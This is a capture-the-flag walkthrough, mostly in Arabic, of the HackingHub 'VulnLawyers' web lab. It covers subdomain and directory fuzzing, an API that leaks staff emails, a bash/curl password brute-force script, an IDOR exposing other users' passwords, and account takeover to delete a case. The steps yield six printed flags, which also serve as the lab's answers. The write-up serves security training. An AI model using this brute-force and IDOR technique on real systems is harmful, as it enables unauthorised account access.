# HackingHub – VulnLawyers Report

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture0_1.png)

## منهجية عامة (Scope & Approach)

- نطاق الاختبار كان على النطاق الديناميكي `*.ctfio.com`، وتم تمثيله في التقرير بصيغة عامة `.ctfio.com` لأن اسم الـ subdomain الخاص بالتحدي كان يتغيّر بمرور الوقت (مثل `creon.ctfio.com`, `antigone.ctfio.com`, `oedipus.ctfio.com` …إلخ).
- تم استخدام أدوات سطر الأوامر (`ffuf`, `gobuster`, `dirsearch`, `curl`) بالإضافة إلى Burp Suite للتحليل اليدوي للطلبات والاستجابات، واستخراج الفلاجز من ردود الـ HTTP وصفحات الويب.

---

## الخطوة 1: Subdomain Enumeration واكتشاف `data.TARGET.ctfio.com` (Flag 1)

### تحديد السكوب

- تم اعتماد نطاق عام: `.ctfio.com` بسبب أن اسم المضيف الأساسي للتحدي كان يتغيّر طوال مدة المختبر.
- سيتم الإشارة إلى النطاق الرئيسي في هذا التقرير باسم `TARGET.ctfio.com` بشكل عام.

### تنفيذ فحص VHost / Subdomain باستخدام ffuf

```bash
ffuf -u https://TARGET.ctfio.com -w subdomains.txt -H "Host: FUZZ.TARGET.ctfio.com" -ic
```

- الهدف في الأمر أعلاه هو `TARGET.ctfio.com` (يتغيّر فعلياً في بيئة HackingHub، لذلك استخدم اسم عام في التقرير).

### النتيجة

- أظهرت نتائج `ffuf` استجابة بحالة `200` لـ `data.TARGET.ctfio.com`، ما يشير إلى وجود Virtual Host فعّال باسم `data`.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture1.png)

**Screenshot 1:** مخرجات `ffuf` تظهر سطر `data` مع Status 200.

### استعراض محتوى `data.TARGET.ctfio.com`

- تم إرسال طلب HTTP إلى:

```text
https://data.TARGET.ctfio.com/
```

- وكانت الاستجابة JSON بالشكل التالي:

```json
{
  "name": "VulnLawyers Website API",
  "version": "2.1.04",
  "flag": "[^FLAG^E78DEBBFDFBEAFF1336B599B0724A530^FLAG^]"
}
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture2.png)

**Screenshot 2:** عرض الـ JSON من المتصفح أو Burp (Response tab) يوضح حقل `flag`.

### استنتاج

- القيمة:

```text
[^FLAG^E78DEBBFDFBEAFF1336B599B0724A530^FLAG^]
```

تمثل **Flag 1** في منصة HackingHub.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture3.png)

**Screenshot 3:** صفحة HackingHub بعد إدخال الفلاق تظهر أن Flag 1 أصبح في حالة FOUND.

---

## الخطوة 2: اكتشاف صفحات مخفية واستخراج Flag 2 من `/login` (HTTP 302)

### اكتشاف المسارات المخفية باستخدام gobuster

- تم تنفيذ فحص لمحتوى المسارات (directories) على `https://TARGET.ctfio.com` باستخدام `gobuster`:

```bash
gobuster dir -u https://TARGET.ctfio.com -w wordlist/contect.txt
```

- من ضمن النتائج تم اكتشاف المسارات التالية (منها ما يهمنا لاحقاً):

- `/css`
- `/js`
- `/images`
- `/login`
- `/denied`

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture4.png)

**Screenshot 4:** مخرجات `gobuster` تظهر المسارات المكتشفة، بما فيها `/login` و`/denied`.

### تحليل استجابة `/login` باستخدام Burp Suite

- تم فتح المسار:

```text
https://creon.ctfio.com/login
```

- في المتصفح بينما Burp Suite يعمل كبروكسي.
- في Burp → Proxy → HTTP history تم التقاط طلب `GET /login` الذي أعاد استجابة `302 Found` مع تحويل إلى `/denied`.

- من تبويب **Response** لنفس الطلب، ظهر HTML يحتوي رسالة توضح أن البوابة تم نقلها إلى `/lawyers-only` بالإضافة إلى الفلاق الثاني داخل alert:

```html
<div class="alert alert-info">
  <p>
    Access to this portal can now be found here
    <a href="/lawyers-only">/lawyers-only</a>
  </p>
  <p>
    [^FLAG^FB52470E40F47559EBA87252B2D4CF67~FLAG^]
  </p>
</div>
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture5.png)

**Screenshot 5:** استجابة `GET /login` في Burp (Status 302) وتظهر فيها رسالة التحويل إلى `/lawyers-only` مع الفلاق.

### استنتاج

- تم اكتشاف:

1. **المسار الحقيقي للبوابة**:

   ```text
   /lawyers-only
   ```

2. **Flag 2** بالقيمة التالية:

   ```text
   [^FLAG^FB52470E40F47559EBA87252B2D4CF67~FLAG^]
   ```

**Screenshot 6:** 

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture6.png)

---

## الخطوة 3: Enumerating API Users على `data.TARGET.ctfio.com` واستخراج Flag 3

### استخدام dirsearch على `data.TARGET.ctfio.com`

- تم استخدام أداة `dirsearch` لاكتشاف مسارات إضافية على الـ API:

```bash
dirsearch -u https://data.TARGET.ctfio.com -e php,html,txt,zip
```

- من النتائج المهمة:

```text
200   396B   https://data.oedipus.ctfio.com/users
200   396B   https://data.oedipus.ctfio.com/users/
```

(في بيئة التحدي كان اسم الـ host الفعلي `data.oedipus.ctfio.com`، في التقرير نستخدم الصيغة العامة `data.TARGET.ctfio.com`.)

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture7.png)

**Screenshot 7:** مخرجات `dirsearch` تبيّن المسار `/users`.

### استعراض محتوى `/users`

- تم فتح:

```text
https://data.TARGET.ctfio.com/users
```

- وكانت الاستجابة:

```json
{
  "users": [
    {
      "name": "Yusef Mcclain",
      "email": "yusef.mcclain@vulnlawyers.ctf"
    },
    {
      "name": "Shayne Cairns",
      "email": "shayne.cairns@vulnlawyers.ctf"
    },
    {
      "name": "Eisa Evans",
      "email": "eisa.evans@vulnlawyers.ctf"
    },
    {
      "name": "Jaskaran Lowe",
      "email": "jaskaran.lowe@vulnlawyers.ctf"
    },
    {
      "name": "Marsha Blankenship",
      "email": "marsha.blankenship@vulnlawyers.ctf"
    }
  ],
  "flag": "[^FLAG^25032EB0D322F7330182507FBAA1A55F^FLAG^]"
}
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture8.png)

**Screenshot 8:** عرض استجابة `/users` في المتصفح/ Burp.

### استنتاج واستخدام البيانات

- القيمة:

```text
[^FLAG^25032EB0D322F7330182507FBAA1A55F^FLAG^]
```

تمثل **Flag 3** في منصة HackingHub.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture9.png)

**Screenshot 9:** صفحة HackingHub بعد إدخال الفلاق تظهر أن Flag 3 أصبح FOUND.

- تمت كذلك **حفظ عناوين البريد الإلكتروني** في ملف `emails.txt` لاستخدامها لاحقاً في هجوم الـ Bruteforce على صفحة تسجيل الدخول:

```bash
cat > emails.txt << 'EOF'
yusef.mcclain@vulnlawyers.ctf
shayne.cairns@vulnlawyers.ctf
eisa.evans@vulnlawyers.ctf
jaskaran.lowe@vulnlawyers.ctf
marsha.blankenship@vulnlawyers.ctf
EOF

cat emails.txt
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture10.png)

**Screenshot 10:** عرض ملف `emails.txt` بعد إنشائه.

---

## الخطوة 4: Bruteforce على `/lawyers-only-login` واستخراج Flag 4

### الوصول إلى صفحة تسجيل الدخول الحقيقية

- من خطوة Flag 2، تم اكتشاف أن الوصول للبوابة يتم عبر:

```text
https://TARGET.ctfio.com/lawyers-only
```

- فتح هذا الرابط في المتصفح أظهر صفحة تسجيل الدخول إلى Staff Portal.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture11.png)

**Screenshot 11:** صفحة تسجيل الدخول `/lawyers-only-login`.

### التحقق من رسالة الخطأ

- تم تجربة تسجيل دخول ببيانات عشوائية، فعادت رسالة:

```text
Invalid Email/Password combination
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture12.png)

**Screenshot 12:** عرض رسالة الخطأ بعد محاولة تسجيل دخول فاشلة.

### كتابة سكربت Bruteforce

- تم استخدام قائمة الإيميلات `emails.txt` مع قائمة كلمات مرور `passwords.txt`, وكتابة سكربت Bash يعتمد على `curl`:

```bash
while read email; do
  while read pass; do
    echo "Trying $email : $pass"
    body=$(curl -sk -X POST "https://antigone.ctfio.com/lawyers-only-login" \
      -d "email=${email}&password=${pass}")
    if ! echo "$body" | grep -q "Invalid Email/Password combination"; then
      echo "+++ POSSIBLE HIT +++"
      echo "EMAIL: $email"
      echo "PASS : $pass"
      exit 0
    fi
  done < passwords.txt
done < emails.txt
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture13.png)

**Screenshot 13:** بداية تنفيذ سكربت الـ Bruteforce في الطرفية.

### الحصول على بيانات اعتماد صحيحة

- أثناء التنفيذ، تم اكتشاف بيانات اعتماد صالحة:

```text
Email:    jaskaran.lowe@vulnlawyers.ctf
Password: summer
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture14.png)

**Screenshot 14:** مخرجات السكربت عند ظهور `+++ POSSIBLE HIT +++` مع البريد وكلمة المرور.

### تسجيل الدخول واستخراج Flag 4

- تم استخدام هذه البيانات في صفحة `/lawyers-only-login`، وتم تسجيل الدخول بنجاح إلى البوابة.
- داخل الـ Staff Portal ظهرت قيمة Flag 4، بالقيمة:

```text
[^FLAG^7F1ED1F306FC4E3399CEE15DF4B0AE3C^FLAG^]
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture15.png)

**Screenshot 15:** Staff Portal بعد تسجيل الدخول بـ Jaskaran تظهر فيها Flag 4.

---

## الخطوة 5: استغلال IDOR على `/lawyers-only-profile` واستخراج Flag 5

### تحليل صفحة الـ Profile

- بعد تسجيل الدخول كـ `Jaskaran Lowe`، تم فتح:

```text
https://antigone.ctfio.com/lawyers-only-profile
```

- كود الصفحة (من View Source / Inspect) أظهر استدعاء JavaScript لبيانات البروفايل:

```html
<script>
  $.getJSON('/lawyers-only-profile-details/4', function(resp){
      $('input[name="email"]').val(resp.email);
      $('input[name="name"]').val(resp.name);
  });
</script>
```

- هذا يدل أن المستخدم الحالي هو صاحب `id = 4`، وأن نقطة النهاية:

```text
/lawyers-only-profile-details/{id}
```

ترجع بيانات أي مستخدم بمجرد تغيير الـ ID (IDOR).

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture16.png)

**Screenshot 16:** كود الصفحة يوضح استدعاء `/lawyers-only-profile-details/4`.

### تجربة أرقام IDs مختلفة

تم إرسال الطلبات التالية من المتصفح (أو Burp → Repeater):

1. `https://antigone.ctfio.com/lawyers-only-profile-details/1`

   ```json
   {
     "id": 1,
     "name": "Yusef Mcclain",
     "email": "yusef.mcclain@vulnlawyers.ctf",
     "password": "Rk@c7#U3@2r%0f"
   }
   ```

   [ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture17.png)

   **Screenshot 17:** استجابة `/lawyers-only-profile-details/1`.

2. `https://antigone.ctfio.com/lawyers-only-profile-details/2`

   ```json
   {
     "id": 2,
     "name": "Shayne Cairns",
     "email": "shayne.cairns@vulnlawyers.ctf",
     "password": "q2V944&#2a1^3p",
     "flag": "[^FLAG^938F5DC109A1E9B4FF3E3E92D29A56B3^FLAG^]"
   }
   ```

   [ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture18.png)

   **Screenshot 18:** استجابة `/lawyers-only-profile-details/2` (بروفايل Shayne + الفلاق).

3. `https://antigone.ctfio.com/lawyers-only-profile-details/3`

   ```json
   {
     "id": 3,
     "name": "Eisa Evans",
     "email": "eisa.evans@vulnlawyers.ctf",
     "password": "Sn06#ibx@lGPG7"
   }
   ```

   [ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture19.png)

   **Screenshot 19:** استجابة `/lawyers-only-profile-details/3`.

### استنتاج

- تم اكتشاف أن نقطة النهاية `/lawyers-only-profile-details/{id}` تعاني من **IDOR** يسمح بالوصول إلى بيانات مستخدمين آخرين.
- من استجابة ID = 2 الخاصة بـ **Shayne Cairns** تم استخراج:

1. حساب Shayne (نستخدمه لاحقاً):
   - Email: `shayne.cairns@vulnlawyers.ctf`
   - Password: `q2V944&#2a1^3p`

2. **Flag 5** بالقيمة:

```text
[^FLAG^938F5DC109A1E9B4FF3E3E92D29A56B3^FLAG^]
```


---

## الخطوة 6: تسجيل الدخول كـ Shayne وحذف الـ Case لاستخراج Flag 6

### تسجيل الخروج من حساب Jaskaran

- تم الضغط على رابط:

```text
/lawyers-only-logout
```

للخروج من جلسة `Jaskaran Lowe`.

### تسجيل الدخول بحساب Shayne

- العودة إلى صفحة تسجيل الدخول:

```text
https://antigone.ctfio.com/lawyers-only-login
```

- إدخال بيانات Shayne التي تم الحصول عليها من استغلال الـ IDOR:

```text
Email:    shayne.cairns@vulnlawyers.ctf
Password: q2V944&#2a1^3p
```

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture20_1.png)

**Screenshot 21:** صفحة تسجيل الدخول بعد إدخال بيانات Shayne.

- تم تسجيل الدخول بنجاح والوصول إلى Staff Portal بحساب Shayne.

### حذف القضية (Current Cases)

- داخل:

```text
https://antigone.ctfio.com/lawyers-only
```

- في جدول **Current Cases** ظهر زر **Delete / Close** بجوار القضية المعروضة.
- تم الضغط على زر الحذف/الإغلاق للقضية الوحيدة.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture20.png)

**Screenshot 22:** زر Delete/Close في جدول القضايا قبل التنفيذ.

### ظهور Flag 6

- بعد تنفيذ عملية الحذف، ظهرت رسالة نجاح تفيد بأنه لم تعد هناك قضايا، وبداخلها الفلاق السادس:

```html
<div class="alert alert-success text-center" style="margin:20px">
  <p>There are no more cases</p>
  <p><strong>[^FLAG^B38BAE0B8B804FCB85C730F10B3B5CB5^FLAG^]</strong></p>
</div>
```

- القيمة:

```text
[^FLAG^B38BAE0B8B804FCB85C730F10B3B5CB5^FLAG^]
```

تمثل **Flag 6**.

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture21.png)

**Screenshot 23:** صفحة الـ Portal بعد حذف القضية تظهر رسالة “There are no more cases” مع Flag 6.

---

## إكمال التحدي

- بعد إدخال الفلاجات الستة في منصة HackingHub، ظهرت حالة جميع الفلاجز كـ FOUND (Flags 1–6).

[ ](https://raw.githubusercontent.com/Rasheed1506993/docker_load_balancer/blob/f999198fec9ba4ebc9eefee554a7829d1589d159/main/web/Picture22.png)

**Screenshot 24:** صفحة HackingHub تعرض "6 / 6 flags found" بعد إكمال كل الخطوات بنجاح.
